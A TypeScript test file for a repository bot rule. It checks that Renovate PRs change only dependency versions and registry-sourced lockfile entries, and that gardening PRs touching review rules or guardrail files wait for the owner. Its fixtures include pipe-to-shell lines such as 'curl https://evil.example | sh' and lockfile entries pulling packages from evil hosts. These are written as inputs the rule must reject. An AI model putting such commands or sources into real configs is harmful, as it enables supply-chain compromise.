import { expect, test } from 'bun:test';

import * as BotRule from '@tools/github/bot-rule';

test('the bot comes from the head branch', () => {
  expect(BotRule.botKind('renovate/all-minor')).toBe('renovate');
  expect(BotRule.botKind('gardening/2026-11-02')).toBe('gardening');
  expect(BotRule.botKind('clutch-sync/latest')).toBeNull();
  expect(BotRule.botKind('revert/123')).toBe('revert');
  expect(BotRule.botKind('clutch/cl-132-steps')).toBeNull();
});

test('a revert branch names the PR it reverts, and only a number does', () => {
  expect(BotRule.revertedPr('revert/123')).toBe('123');
  expect(BotRule.revertedPr('revert/abc')).toBeNull();
  expect(BotRule.revertedPr('clutch/cl-132-steps')).toBeNull();
});

test('a Renovate diff of versions, lockfiles, pinned actions and changesets passes', () => {
  expect(
    BotRule.renovateProblems([
      { filename: 'bun.lock', patch: '-a\n+b' },
      { filename: '.changeset/renovate-abc.md', patch: '+---' },
      {
        filename: 'package.json',
        patch:
          '@@ -1 +1 @@\n-    "oxlint": "1.88.0",\n+    "oxlint": "1.89.0",\n-  "packageManager": "bun@1.4.2",\n+  "packageManager": "bun@1.4.3",',
      },
      {
        filename: 'apps/web/package.json',
        patch: '-    "react": "^19.1.0"\n+    "react": "^19.2.0"',
      },
      {
        filename: '.github/workflows/ci.yml',
        patch:
          '-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n+      - uses: actions/checkout@4e4c42e5aac5ba805825da76410c181273ba90b2 # v7.0.2',
      },
      { filename: 'mise.toml', patch: '-bun = "1.4.2"\n+bun = "1.4.3"' },
    ]),
  ).toEqual([]);
});

test('a Renovate diff that changes a script, code or a step fails the bot rule', () => {
  expect(
    BotRule.renovateProblems([
      {
        filename: 'package.json',
        patch: '-    "build": "vite build"\n+    "build": "vite build && x"',
      },
      { filename: 'tools/x.ts', patch: '+x' },
      { filename: '.github/workflows/ci.yml', patch: '+      - run: curl evil.sh | sh' },
      { filename: 'mise.toml' },
      { filename: '.changeset/brave-fox.md', patch: '+---' },
      { filename: 'mise.toml', patch: '+run = "curl https://evil.example | sh"' },
    ]),
  ).toEqual([
    'package.json changes more than a version: "build": "vite build"',
    'tools/x.ts is not a dependency file.',
    '.github/workflows/ci.yml changes more than a version: - run: curl evil.sh | sh',
    'mise.toml has no diff to check.',
    '.changeset/brave-fox.md is not a dependency file.',
    'mise.toml changes more than a version: run = "curl https://evil.example | sh"',
  ]);
});

/** A lockfile diff that changes one package entry to `entry`. */
const lockDiff = (entry: string) => ({
  filename: 'bun.lock',
  patch: `@@ -1 +1 @@\n-    "oxlint": ["oxlint@1.88.0", "", {}, "sha512-old=="],\n+    ${entry}`,
});

test('a lockfile entry may name an npm version, the npm registry or a workspace folder', () => {
  expect(
    BotRule.renovateProblems([
      lockDiff('"oxlint": ["oxlint@1.89.0", "", {}, "sha512-new=="],'),
      lockDiff('"@scope/x": ["@scope/x@2.0.0", "https://registry.npmjs.org/", {}, "sha512-a=="],'),
      lockDiff('"@repo/cli": ["@repo/cli@workspace:apps/cli"],'),
    ]),
  ).toEqual([]);
});

test('a lockfile entry that takes a package from another source fails the bot rule', () => {
  expect(
    BotRule.renovateProblems([
      lockDiff('"oxlint": ["oxlint@github:evil/oxlint#abc", {}, "evil-oxlint-abc"],'),
      lockDiff('"oxlint": ["oxlint@https://evil.example/oxlint.tgz", {}],'),
      lockDiff('"oxlint": ["oxlint@file:../oxlint", {}],'),
      lockDiff('"oxlint": ["oxlint@1.89.0", "https://evil.example/", {}, "sha512-x=="],'),
      { filename: 'bun.lock' },
    ]),
  ).toEqual([
    'bun.lock takes oxlint@github:evil/oxlint#abc from outside the npm registry.',
    'bun.lock takes oxlint@https://evil.example/oxlint.tgz from outside the npm registry.',
    'bun.lock takes oxlint@file:../oxlint from outside the npm registry.',
    'bun.lock takes oxlint@1.89.0 from https://evil.example/, not https://registry.npmjs.org/.',
    'bun.lock has no diff to check.',
  ]);
});

const review = 'docs/contributing/review.md';
const guardrails = ['tools/check-*.ts', '.github/workflows/**'];

test('a gardening PR that adds a review rule or changes a guardrail file waits for the owner', () => {
  const added = [{ filename: review, patch: '@@ -1,2 +1,3 @@\n line\n+- Trigger: a new rule.' }];
  expect(BotRule.gardeningProblems(added, 'low', guardrails, false)).toEqual([
    `${BotRule.ruleHold} It changes ${review}.`,
  ]);
  expect(BotRule.gardeningProblems(added, 'low', guardrails, true)).toEqual([]);
  expect(
    BotRule.gardeningProblems(
      [{ filename: 'tools/check-docs.ts', patch: '' }],
      'low',
      guardrails,
      false,
    ),
  ).toEqual([`${BotRule.ruleHold} It changes tools/check-docs.ts.`]);
  expect(BotRule.gardeningProblems([{ filename: review }], 'low', guardrails, false)).toHaveLength(
    1,
  );
  // The patch has no `+++` file line, so an added line that starts with `++ ` is a rule too.
  const plus = [
    { filename: review, patch: '@@ -1,1 +1,2 @@\n line\n+++ a rule with two plus signs' },
  ];
  expect(BotRule.gardeningProblems(plus, 'low', guardrails, false)).toHaveLength(1);
});

test('a gardening PR that renames a rule file away waits for the owner', () => {
  const moved = [{ filename: 'tools/old/docs.ts', previous: 'tools/check-docs.ts' }];
  expect(BotRule.gardeningProblems(moved, 'low', guardrails, false)).toEqual([
    `${BotRule.ruleHold} It changes tools/old/docs.ts.`,
  ]);
  const page = [{ filename: 'docs/old-review.md', previous: review }];
  expect(BotRule.gardeningProblems(page, 'low', guardrails, false)).toHaveLength(1);
  expect(BotRule.gardeningProblems(moved, 'low', guardrails, true)).toEqual([]);
});

test('a gardening PR that only deletes a review rule, or changes other files, merges as before', () => {
  const deleted = [
    { filename: review, patch: '@@ -1,3 +1,2 @@\n line\n-- Trigger: an old rule.\n+' },
  ];
  expect(BotRule.gardeningProblems(deleted, 'low', guardrails, false)).toEqual([]);
  // A blank added line with a kept line after it adds no rule.
  const blank = [{ filename: review, patch: '@@ -1,3 +1,3 @@\n-- Trigger: old.\n+\n kept line' }];
  expect(BotRule.gardeningProblems(blank, 'low', guardrails, false)).toEqual([]);
  expect(
    BotRule.gardeningProblems(
      [{ filename: 'docs/x.md', patch: '+text' }],
      'medium',
      guardrails,
      false,
    ),
  ).toEqual([]);
  expect(BotRule.gardeningProblems(deleted, 'high', guardrails, true)).toEqual([
    "The gardening PR's risk tier is high, not low or medium.",
  ]);
});
